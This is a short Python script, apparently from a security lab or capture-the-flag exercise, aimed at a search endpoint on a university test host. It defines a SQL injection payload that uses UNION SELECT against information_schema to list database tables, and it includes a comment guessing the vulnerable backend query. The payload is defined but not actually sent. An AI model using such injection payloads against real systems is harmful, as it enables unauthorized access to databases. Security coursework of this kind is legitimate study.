import requests

inject = """' UNION SELECT name,type FROM information_schema WHERE type = 'table'; --"""
response = requests.get("http://cns-test.idlab.uantwerpen.be:50010/search", params={"q": ""})

print(response.status_code)
print(response.text)

# SELECT description, name FROM results WHERE description LIKE '%<q>%' OR name LIKE '%<q>%'